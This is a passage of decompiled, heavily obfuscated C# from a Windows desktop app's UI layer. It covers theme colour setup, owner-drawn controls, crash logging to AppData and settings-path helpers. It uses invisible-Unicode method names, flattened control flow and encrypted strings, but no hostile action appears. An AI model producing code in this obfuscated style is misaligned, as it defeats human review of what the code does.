						while (true)
						{
							uint num2;
							switch ((num2 = (uint)(num5 ^ 0x72DA4963)) % 3)
							{
							case 2u:
								break;
							default:
								goto end_IL_0106;
							case 1u:
								goto IL_0124;
							case 0u:
								goto end_IL_0106;
							}
							goto IL_0101;
							IL_0124:
							((IDisposable)solidBrush).Dispose();
							num5 = (int)(num2 * 1797614362) ^ -591865219;
							continue;
							end_IL_0106:
							break;
						}
						break;
					}
				}
			}
		}

		static Graphics _200E_206C_200F_200E_202D_202D_200C_206A_202D_200B_206C_206C_206C_202D_206D_200D_200D_200D_200D_206E_206E_206F_200D_200B_202A_200B_202E_202D_206E_206F_202E_206B_206E_200E_206E_206C_200E_200C_206D_206D_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _200F_206D_206B_202B_206B_200F_206C_202D_200B_202E_202B_202D_206B_202A_202A_200B_206D_200D_202D_206F_200D_206F_202E_202E_202C_206B_206C_206D_200B_200C_200E_200C_202B_200F_202C_206A_202C_206F_206F_202E_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static int _206D_200C_202C_202D_200F_200E_202C_202D_200F_206C_200D_206C_206D_200E_206E_200E_206A_200F_206D_206A_206B_202D_206C_206A_202B_202D_206C_200F_200C_202C_200F_200B_202B_206D_202C_202D_200B_200E_202A_200F_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _206D_206A_202C_206D_200B_206B_206E_202B_206A_202C_206D_202C_206F_200E_202D_200D_202E_206D_200F_206F_206D_202C_206B_200B_206E_200B_206A_206A_206E_200E_202D_200C_206D_200B_200B_206D_206D_200C_202E_200F_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Pen _202A_200C_202D_206B_202A_206F_206B_206E_206F_200D_206C_200B_206E_200D_200B_206E_202E_206D_206F_202A_202D_206F_202D_202C_206B_202C_200D_200B_200E_202C_202E_200C_200B_200F_200D_202D_200D_206D_200C_200D_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _200D_200B_200B_206B_206C_200F_200C_200B_206C_206E_206B_206E_200B_206C_202A_202C_200D_202A_206E_200D_200C_202D_206B_206D_206B_200B_200E_200E_200C_200B_202A_200D_206E_202C_206E_200F_202D_200F_200D_206F_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}

		static void _206E_202B_206E_202A_206D_202E_200B_202D_202B_206C_200F_202E_206E_202D_206A_206F_200F_206E_202E_206B_200C_206A_206C_202A_200B_206C_202C_206B_206B_206A_202C_206F_202B_202E_202D_202B_200F_206A_206E_200F_202E(IDisposable P_0)
		{
			P_0.Dispose();
		}

		static SolidBrush _200D_206E_206C_200B_200E_206C_200D_200B_200F_202D_206B_202E_202E_206C_202E_206C_200D_202C_202C_202D_202E_202B_206E_202B_200E_206E_206C_206F_206A_202B_200F_202B_200E_206D_206A_202D_206F_200C_206D_206B_202E(Color P_0)
		{
			return new SolidBrush(P_0);
		}

		static void _200D_200F_206E_202C_200C_200B_200E_206B_206A_202E_206B_200B_202D_202E_206D_200C_206A_206D_202D_200B_206C_206D_206D_202B_206A_200E_202A_206A_200C_200B_200D_206F_200B_206F_202B_200C_200C_206B_200D_202E(Graphics P_0, Brush P_1, int P_2, int P_3, int P_4, int P_5)
		{
			P_0.FillEllipse(P_1, P_2, P_3, P_4, P_5);
		}
	}

	[CompilerGenerated]
	private sealed class _Rm
	{
		public ComboBox _hL;

		public void _nh(object P_0, DrawItemEventArgs P_1)
		{
			if (P_1.Index < 0)
			{
				goto IL_000c;
			}
			goto IL_00f8;
			IL_000c:
			int num = 875270350;
			goto IL_0011;
			IL_0011:
			SolidBrush solidBrush = default;
			SolidBrush solidBrush2 = default;
			bool flag = default;
			while (true)
			{
				uint num2;
				Color color;
				switch ((num2 = (uint)(num ^ 0x32A05562)) % 8)
				{
				case 3u:
					break;
				case 6u:
					P_1.Graphics.DrawString(_hL.Items[P_1.Index].ToString(), _hL.Font, solidBrush, P_1.Bounds.X + 8, P_1.Bounds.Y + 4);
					num = (int)((num2 * 879923204) ^ 0xF010F78);
					continue;
				case 0u:
					goto IL_00ae;
				case 1u:
					solidBrush2.Dispose();
					if (!flag)
					{
						num = (int)(num2 * 1489733642) ^ -1247626033;
						continue;
					}
					color = _qL;
					goto IL_011d;
				case 5u:
					goto IL_00f8;
				case 7u:
					color = _7d;
					goto IL_011d;
				case 4u:
					return;
				default:
					{
						solidBrush.Dispose();
						return;
					}
					IL_011d:
					solidBrush = new SolidBrush(color);
					num = 371997020;
					continue;
				}
				break;
			}
			goto IL_000c;
			IL_00ae:
			Color color2 = _FM;
			goto IL_00ba;
			IL_00ba:
			solidBrush2 = new SolidBrush(color2);
			P_1.Graphics.FillRectangle(solidBrush2, P_1.Bounds);
			num = 1534337139;
			goto IL_0011;
			IL_00f8:
			flag = (P_1.State & DrawItemState.Selected) == DrawItemState.Selected;
			if (flag)
			{
				color2 = _oi;
				goto IL_00ba;
			}
			num = 1003478890;
			goto IL_0011;
		}

		static int _206C_206D_206D_206F_202A_202A_202A_206C_206D_206C_202C_206B_202C_206C_206C_200E_206B_200B_206D_206E_206E_200B_206F_202E_206F_202D_200F_202C_200D_200F_202E_206E_206F_202D_200D_206E_202A_202C_206F_200C_202E(DrawItemEventArgs P_0)
		{
			return P_0.Index;
		}

		static DrawItemState _200E_206F_206A_200B_206C_206F_202C_200B_206F_200D_202C_200B_200D_202C_200D_206A_202A_200C_200E_200E_200D_206F_202E_200D_200E_206B_202B_206F_206A_206A_206F_206F_202B_200F_202B_200F_200D_200E_202A_206E_202E(DrawItemEventArgs P_0)
		{
			return P_0.State;
		}

		static SolidBrush _202D_206C_202B_200F_202A_200F_202B_206B_202A_200D_206F_200D_202D_202C_206E_206C_202E_200C_206C_206B_206C_200B_206F_206C_206E_202C_202D_206D_206C_200D_206D_200F_206D_206B_200C_206D_200D_202D_202A_206A_202E(Color P_0)
		{
			return new SolidBrush(P_0);
		}

		static Graphics _206A_206D_206E_206F_200D_202A_200C_202E_202C_200F_206B_206F_202A_206D_200D_202D_206B_202A_202A_202E_206E_206C_200E_206D_206B_202A_206A_206A_206C_206A_200D_206D_200E_202D_202D_200D_206F_206B_206F_202C_202E(DrawItemEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static Rectangle _206E_202B_200B_202A_206F_206E_200B_206B_200C_206C_206D_200F_202B_202B_200D_200D_200B_202A_202A_200C_206D_202B_206A_202D_200F_200D_206F_206B_200E_200D_206D_202E_206B_200F_200D_200F_206F_200D_200C_206F_202E(DrawItemEventArgs P_0)
		{
			return P_0.Bounds;
		}

		static void _206D_200F_200B_206D_206F_202B_206D_200E_200F_202E_206E_200E_200C_200F_200E_200C_206E_202C_206B_206C_206F_200B_202C_206D_206D_206A_200C_200F_200C_206A_202D_200E_200F_206A_200B_206A_206C_200E_206F_202B_202E(Graphics P_0, Brush P_1, Rectangle P_2)
		{
			P_0.FillRectangle(P_1, P_2);
		}

		static void _206E_200D_202D_202E_200D_200C_206B_206E_202B_206F_206C_200E_200E_206A_206A_206E_206E_200E_200B_206A_202B_206D_200F_200E_206E_200F_200D_206D_200E_202D_206C_200B_202E_202A_200B_206A_200D_200B_200C_202D_202E(Brush P_0)
		{
			P_0.Dispose();
		}

		static ComboBox.ObjectCollection _200C_206E_206F_200C_200B_206E_202C_206D_206A_202D_202E_206F_200E_206E_200F_202D_206C_200C_206B_206B_200F_206E_206E_200C_202B_200F_206D_200B_202B_202D_206F_206D_202B_206D_206F_202E_200B_206B_206B_206B_202E(ComboBox P_0)
		{
			return P_0.Items;
		}

		static object _200C_200E_206D_202E_206F_202E_202C_200B_206B_206C_202D_206D_206A_200D_202B_200C_200F_206D_202E_200F_202E_206C_200D_200E_206F_206C_206B_202E_200F_200C_206B_202C_206C_200D_206A_200E_206C_202A_200F_206F_202E(ComboBox.ObjectCollection P_0, int P_1)
		{
			return P_0[P_1];
		}

		static string _206E_200C_206B_206C_206A_200F_206C_202B_202C_206C_202C_206C_206B_206B_200E_202C_202D_200F_206F_206E_206C_206D_202A_206F_202A_202A_200B_200E_206D_206E_206D_202D_202B_202D_206D_206F_200C_200E_202D_202C_202E(object P_0)
		{
			return P_0.ToString();
		}

		static Font _206A_206E_206A_200D_206E_206A_202A_202A_206F_206C_202E_206F_206E_202D_206D_206A_206E_206C_206C_206B_206D_200C_206B_206F_206F_206E_202B_206C_200C_206E_202E_202B_206E_200D_200E_206C_200B_206E_202D_206B_202E(Control P_0)
		{
			return P_0.Font;
		}

		static void _202E_200B_200D_200D_206A_202A_202B_206D_206F_202B_202A_206B_206A_206C_206A_206E_206D_206A_202E_200C_200C_206A_200D_206A_200F_202E_200B_202C_206F_202D_202B_202D_206A_200C_206A_200E_202A_202E_206A_202C_202E(Graphics P_0, string P_1, Font P_2, Brush P_3, float P_4, float P_5)
		{
			P_0.DrawString(P_1, P_2, P_3, P_4, P_5);
		}
	}

	private static int _SH;

	public static Func<int, string, string, string, string, string, string, DialogResult> _Ak;

	public static IWin32Window _zH;

	public static Action _eJ;

	public static Color _wF = ColorTranslator.FromHtml(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(449724018));

	public static Color _f = ColorTranslator.FromHtml(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(250448088));

	public static Color _Ve = ColorTranslator.FromHtml(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(250448088));

	public static Color _FM;

	public static Color _ae;

	public static Color _Kj;

	public static Color _Fb;

	public static Color _7d;

	public static Color _K;

	public static Color _FC;

	public static Color _XB;

	public static Color _oi;

	public static Color _9c;

	public static Color _2G;

	public static Color _5G;

	public static Color _Wh;

	public static Color _jD;

	public static Color _4H;

	public static Color _Di;

	public static Color _qD;

	public static Color _P;

	public static Color _qL;

	public static Color _Ig;

	public static Color _Bh;

	public static Color _hd;

	public static Color _yf;

	public static Color _GL;

	public static Color _zC;

	public static Color _BI;

	public static Color _Pg;

	public static Color _ZK;

	public static Color _sc;

	public static Color _Kf;

	public static Color _le;

	public static Color _4E;

	public static Color _Rd;

	public static Color _QC;

	public static Color _Ej;

	public static Color _gg;

	public static Color _tF;

	public static Color _3c;

	public static Color _Ud;

	public static Color _YE;

	public static Color _qb;

	public static Color _Ie;

	public static Color _IB;

	public static Color _3d;

	public static Color _Bi;

	public static Color _fH;

	public static Color _5C;

	public static Color _Fl;

	public static Color _UB;

	public static Color _jI;

	public static Color _Aj;

	public static Color _Ek;

	public static Color _qi;

	public static Color _bC;

	public static Color _Hj;

	public static Color _LH;

	public static Color _2e;

	public static Color _vF;

	public static readonly _jF[] _MJ;

	public static string _ch;

	public static _jF _Jl;

	public static readonly Font _1J;

	public static readonly Font _AC;

	public static readonly Font _Wj;

	public static readonly Font _ab;

	public static readonly Font _3E;

	public static readonly Font _xJ;

	public static readonly Font _Yg;

	public static readonly Font _ye;

	private static Mutex _eE;

	public static string _ih;

	public static bool _yc;

	[CompilerGenerated]
	private static ThreadExceptionEventHandler _x;

	[CompilerGenerated]
	private static UnhandledExceptionEventHandler _2K;

	[CompilerGenerated]
	private static Func<Control, int, int, string, Panel> _4h;

	[CompilerGenerated]
	private static Func<byte[], Image> _CC;

	public static void _Al()
	{
		Application.SetUnhandledExceptionMode(UnhandledExceptionMode.CatchException);
		if (_x == null)
		{
			goto IL_000d;
		}
		goto IL_0053;
		IL_000d:
		int num = 1039732095;
		goto IL_0012;
		IL_0012:
		while (true)
		{
			uint num2;
			switch ((num2 = (uint)(num ^ 0x3AD99545)) % 4)
			{
			case 0u:
				break;
			default:
				return;
			case 2u:
				_x = (object P_0, ThreadExceptionEventArgs P_1) =>
				{
					_5i(P_1.Exception);
				};
				num = (int)((num2 * 2100591230) ^ 0x5FEE6D0C);
				continue;
			case 1u:
				goto IL_0053;
			case 3u:
				return;
			}
			break;
		}
		goto IL_000d;
		IL_0053:
		Application.ThreadException += _x;
		AppDomain.CurrentDomain.UnhandledException += (object P_0, UnhandledExceptionEventArgs P_1) =>
		{
			_5i(P_1.ExceptionObject as Exception);
		};
		num = 1400804534;
		goto IL_0012;
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static string _mG()
	{
		return Path.Combine(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-2021892198), _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(263892302)), _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(1930148902));
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static void _5i(Exception P_0)
	{
		string text = "";
		try
		{
			text = _mG();
			StringBuilder stringBuilder = default;
			string directoryName = default;
			while (true)
			{
				IL_000c:
				int num = 1698437967;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x2D92EEC0)) % 7)
					{
					case 4u:
						break;
					case 6u:
						stringBuilder = new StringBuilder();
						stringBuilder.AppendLine(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(1279007758) + DateTime.Now.ToString(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1479255067)) + _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-990006093));
						stringBuilder.AppendLine((P_0 == null) ? _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1500278752) : P_0.ToString());
						num = 268236208;
						continue;
					case 0u:
					{
						int num3;
						int num4;
						if (!string.IsNullOrEmpty(directoryName))
						{
							num3 = -2130653548;
							num4 = num3;
						}
						else
						{
							num3 = -441164564;
							num4 = num3;
						}
						num = num3 ^ ((int)num2 * -153014091);
						continue;
					}
					case 3u:
						directoryName = Path.GetDirectoryName(text);
						num = (int)((num2 * 329361822) ^ 0x62AC8E45);
						continue;
					case 1u:
						Directory.CreateDirectory(directoryName);
						num = ((int)num2 * -602847607) ^ -2058384448;
						continue;
					case 5u:
						stringBuilder.AppendLine();
						num = ((int)num2 * -1915619521) ^ -1067500866;
						continue;
					default:
						File.AppendAllText(text, stringBuilder.ToString(), new UTF8Encoding(encoderShouldEmitUTF8Identifier: false));
						goto end_IL_0011;
					}
					goto IL_000c;
					continue;
					end_IL_0011:
					break;
				}
				break;
			}
		}
		catch
		{
		}
		if (Interlocked.Exchange(ref _SH, 1) != 1)
		{
			try
			{
				MessageBox.Show(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-509266024) + text + _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(1386629699), _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1492805043), MessageBoxButtons.OK, MessageBoxIcon.Exclamation);
			}
			catch
			{
			}
			Interlocked.Exchange(ref _SH, 0);
		}
	}

	private static Color _sk(Color P_0, Color P_1, double P_2)
	{
		if (P_2 < 0.0)
		{
			goto IL_000c;
		}
		goto IL_0050;
		IL_000c:
		int num = -2026243983;
		goto IL_0011;
		IL_0011:
		while (true)
		{
			uint num2;
			switch ((num2 = (uint)(num ^ -1491766180)) % 5)
			{
			case 2u:
				break;
			case 1u:
				P_2 = 0.0;
				num = ((int)num2 * -769124072) ^ -885290620;
				continue;
			case 4u:
				goto IL_0050;
			case 0u:
				P_2 = 1.0;
				num = ((int)num2 * -161245915) ^ 0x70AD365C;
				continue;
			default:
				return Color.FromArgb((int)((double)(int)P_0.A + (double)(P_1.A - P_0.A) * P_2), (int)((double)(int)P_0.R + (double)(P_1.R - P_0.R) * P_2), (int)((double)(int)P_0.G + (double)(P_1.G - P_0.G) * P_2), (int)((double)(int)P_0.B + (double)(P_1.B - P_0.B) * P_2));
			}
			break;
		}
		goto IL_000c;
		IL_0050:
		int num3;
		if (P_2 <= 1.0)
		{
			num = -1126972486;
			num3 = num;
		}
		else
		{
			num = -1905388494;
			num3 = num;
		}
		goto IL_0011;
	}

	private static Color _Jh(Color P_0, int P_1)
	{
		return Color.FromArgb(P_1, P_0.R, P_0.G, P_0.B);
	}

	public static Color _yG(Color P_0)
	{
		double num = (0.2126 * (double)(int)P_0.R + 0.7152 * (double)(int)P_0.G + 0.0722 * (double)(int)P_0.B) / 255.0;
		if (!(num > 0.55))
		{
			while (true)
			{
				uint num2;
				switch ((num2 = 1664658533u) % 3)
				{
				case 0u:
					continue;
				case 2u:
					return Color.FromArgb(250, 249, 245);
				}
				break;
			}
		}
		return Color.FromArgb(18, 20, 24);
	}

	public static void _5d(_jF P_0)
	{
		if (P_0 == null)
		{
			goto IL_0006;
		}
		goto IL_04d2;
		IL_0006:
		int num = -822741804;
		goto IL_000b;
		IL_000b:
		Color aK = default;
		Color kh = default;
		Color uD = default;
		Color pj = default;
		Color pk = default;
		Color dI = default;
		Color hH = default;
		Color af = default;
		Color tj = default;
		while (true)
		{
			uint num2;
			switch ((num2 = (uint)(num ^ -506858027)) % 44)
			{
			case 32u:
				break;
			case 10u:
				_Ej = _sk(aK, kh, 0.22);
				_gg = kh;
				num = ((int)num2 * -726806197) ^ 0x1BBCAE25;
				continue;
			case 27u:
				_Ve = aK;
				_jI = aK;
				num = (int)((num2 * 366541312) ^ 0xB8E7EB6);
				continue;
			case 41u:
				_Pg = _yG(uD);
				num = ((int)num2 * -355757637) ^ 0x2B19FD77;
				continue;
			case 15u:
				pj = P_0._Pj;
				pk = P_0._Pk;
				dI = P_0._dI;
				num = ((int)num2 * -86229344) ^ -909108844;
				continue;
			case 34u:
				_FC = _sk(dI, pj, 0.28);
				num = ((int)num2 * -1498353281) ^ -1385728259;
				continue;
			case 0u:
				_wF = pj;
				num = (int)((num2 * 2142505733) ^ 0x4F7CBFA);
				continue;
			case 19u:
				_FM = aK;
				_Fb = _sk(aK, pj, 0.35);
				num = ((int)num2 * -1261836275) ^ -675709867;
				continue;
			case 26u:
				_5G = uD;
				num = (int)(num2 * 634816992) ^ -1114384106;
				continue;
			case 9u:
				P_0 = _MJ[6];
				num = ((int)num2 * -676846088) ^ 0x799FD017;
				continue;
			case 30u:
				_BI = _Jh(pk, 24);
				num = ((int)num2 * -1026978375) ^ 0x889A2C6;
				continue;
			case 22u:
				_XB = _sk(dI, pj, 0.12);
				_oi = kh;
				_9c = _sk(kh, Color.White, 0.16);
				_2G = _sk(kh, Color.Black, 0.16);
				num = ((int)num2 * -1232920900) ^ -168738485;
				continue;
			case 20u:
				_Ud = _Wh;
				num = ((int)num2 * -390956324) ^ -1421943353;
				continue;
			case 17u:
				_ZK = _sk(aK, pk, 0.07);
				_sc = _sk(aK, pk, 0.11);
				_Kf = _sk(aK, pk, 0.15);
				_le = _sk(aK, hH, 0.15);
				num = (int)((num2 * 2019473647) ^ 0xF733400);
				continue;
			case 25u:
				_Kj = _sk(aK, pk, 0.32);
				num = (int)((num2 * 1781008597) ^ 0xCF8BC39);
				continue;
			case 2u:
				_tF = kh;
				_3c = uD;
				num = (int)(num2 * 1048300190) ^ -1593693151;
				continue;
			case 38u:
				_YE = _jD;
				_qb = _yG(uD);
				_Ie = _sk(aK, uD, 0.15);
				num = ((int)num2 * -739150978) ^ -1710064218;
				continue;
			case 16u:
				_Di = af;
				num = (int)((num2 * 1410447415) ^ 0x6D6A2136);
				continue;
			case 23u:
				_ch = P_0._9e;
				aK = P_0._AK;
				num = ((int)num2 * -375062607) ^ 0xD35065D;
				continue;
			case 7u:
				_3d = _sk(aK, uD, 0.25);
				num = ((int)num2 * -128018831) ^ -153864010;
				continue;
			case 6u:
				_4E = _sk(aK, pk, 0.05);
				_Rd = _sk(aK, tj, 0.16);
				num = (int)((num2 * 321026313) ^ 0x6264B846);
				continue;
			case 5u:
				hH = P_0._hH;
				num = ((int)num2 * -1565820071) ^ -82665770;
				continue;
			case 12u:
				_Bh = _sk(aK, kh, 0.14);
				num = (int)(num2 * 1251894984) ^ -1365269149;
				continue;
			case 8u:
				_UB = _Jh(Color.Black, 20);
				num = (int)(num2 * 868550123) ^ -1103497074;
				continue;
			case 36u:
				_yf = _sk(dI, pj, 0.35);
				num = ((int)num2 * -397582169) ^ 0x27C21780;
				continue;
			case 14u:
				goto IL_04d2;
			case 3u:
				_IB = _sk(aK, uD, 0.2);
				num = ((int)num2 * -1828463426) ^ -1867150292;
				continue;
			case 43u:
				_Aj = _Jh(pk, 10);
				_qi = _Jh(Color.White, P_0._Ec ? 26 : 180);
				_bC = _Jh(Color.Black, 16);
				num = -1784693031;
				continue;
			case 13u:
				kh = P_0._Kh;
				uD = P_0._UD;
				num = ((int)num2 * -831498006) ^ -213838614;
				continue;
			case 37u:
				_GL = _sk(aK, pk, 0.12);
				num = ((int)num2 * -1341020089) ^ -402712629;
				continue;
			case 29u:
				_Fl = _Jh(Color.Black, 20);
				num = ((int)num2 * -1223014427) ^ 0x3F2E65E8;
				continue;
			case 21u:
				_QC = _sk(aK, kh, 0.09);
				num = ((int)num2 * -1089496649) ^ -751833084;
				continue;
			case 18u:
				af = P_0._Af;
				tj = P_0._Tj;
				num = ((int)num2 * -367521846) ^ -853059723;
				continue;
			case 11u:
				_qD = _sk(aK, pj, 0.45);
				_P = _sk(pk, aK, 0.16);
				_qL = _yG(kh);
				_Ig = _sk(aK, kh, 0.08);
				num = (int)((num2 * 731655690) ^ 0x3F2EA69F);
				continue;
			case 31u:
				_ae = _sk(aK, pk, 0.15);
				num = (int)((num2 * 1414138715) ^ 0x716A63BD);
				continue;
			case 39u:
				_f = aK;
				num = (int)(num2 * 1398524812) ^ -1886680158;
				continue;
			case 1u:
				_7d = pk;
				_K = dI;
				num = ((int)num2 * -857350924) ^ -1843089645;
				continue;
			case 35u:
				_Wh = _sk(uD, Color.White, 0.16);
				_jD = _sk(uD, Color.Black, 0.16);
				num = ((int)num2 * -1183453193) ^ 0x62D39780;
				continue;
			case 40u:
				_Hj = Color.Black;
				_LH = _Jh(Color.White, P_0._Ec ? 28 : 170);
				num = -33020475;
				continue;
			case 42u:
				_hd = _sk(aK, pk, 0.05);
				num = (int)(num2 * 1256982250) ^ -200972147;
				continue;
			case 4u:
				_4H = hH;
				num = ((int)num2 * -1538019924) ^ 0x768493DD;
				continue;
			case 28u:
				_Bi = _sk(uD, pk, 0.35);
				_fH = _ae;
				_Ek = _ae;
				_5C = _Jh(Color.White, P_0._Ec ? 18 : 120);
				num = -1518221136;
				continue;
			case 33u:
				_zC = kh;
				num = ((int)num2 * -556496283) ^ -35801522;
				continue;
			default:
				_2e = _Jh(Color.Black, 20);
				_vF = _sk(dI, pk, 0.3);
				return;
			}
			break;
		}
		goto IL_0006;
		IL_04d2:
		_Jl = P_0;
		num = -381022090;
		goto IL_000b;
	}

	public static _jF _aM(string P_0)
	{
		int num = 0;
		while (true)
		{
			int num2;
			int num3;
			if (num >= _MJ.Length)
			{
				num2 = 378114882;
				num3 = num2;
			}
			else
			{
				num2 = 825365058;
				num3 = num2;
			}
			while (true)
			{
				uint num4;
				switch ((num4 = (uint)(num2 ^ 0x7BB96F1F)) % 6)
				{
				case 2u:
					num2 = 825365058;
					continue;
				case 5u:
				{
					int num5;
					if (_MJ[num]._9e == P_0)
					{
						num2 = 283108503;
						num5 = num2;
					}
					else
					{
						num2 = 1031489141;
						num5 = num2;
					}
					continue;
				}
				case 3u:
					break;
				case 0u:
					num++;
					num2 = 810496652;
					continue;
				case 4u:
					return _MJ[num];
				default:
					return _MJ[0];
				}
				break;
			}
		}
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static string _hi()
	{
		string result = default;
		try
		{
			string text = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1935583807));
			Directory.CreateDirectory(text);
			while (true)
			{
				IL_0020:
				int num = 2111311149;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x27B2642D)) % 3)
					{
					case 0u:
						break;
					default:
						goto end_IL_0025;
					case 1u:
						goto IL_0042;
					case 2u:
						goto end_IL_0025;
					}
					goto IL_0020;
					IL_0042:
					result = Path.Combine(text, _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1066423624));
					num = 930885927;
					continue;
					end_IL_0025:
					break;
				}
				break;
			}
		}
		catch
		{
			result = Path.Combine(Path.GetDirectoryName(Application.ExecutablePath), _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1112972212));
		}
		return result;
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static string _Gh()
	{
		return Path.Combine(Path.GetDirectoryName(Application.ExecutablePath), _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(522005671));
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static void _vL()
	{
		try
		{
			string path = _hi();
			string text5 = default;
			string text6 = default;
			string text2 = default;
			string text8 = default;
			string text14 = default;
			string text12 = default;
			string text11 = default;
			string text9 = default;
			string[] array = default;
			int num16 = default;
			int num7 = default;
			string text10 = default;
			string text13 = default;
			string text7 = default;
			_jF jF = default;
			string text4 = default;
			string text = default;
			string text3 = default;
			while (true)
			{
				int num = 343358781;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0xDEF749E)) % 60)
					{
					case 31u:
						break;
					default:
						return;
					case 34u:
					{
						int num5;
						int num6;
						if (text5 == null)
						{
							num5 = -1285647589;
							num6 = num5;
						}
						else
						{
							num5 = -1605455067;
							num6 = num5;
						}
						num = num5 ^ (int)(num2 * 1978721770);
						continue;
					}
					case 16u:
						text6 = text2;
						num = ((int)num2 * -1981600860) ^ -432620243;
						continue;
					case 28u:
						num = ((int)num2 * -1628516218) ^ -1025655267;
						continue;
					case 39u:
					{
						int num23;
						if (!(text8 == _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1725333262)))
						{
							num = 122428660;
							num23 = num;
						}
						else
						{
							num = 1946733542;
							num23 = num;
						}
						continue;
					}
					case 47u:
					{
						int num32;
						if (!(text8 == _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-185393179)))
						{
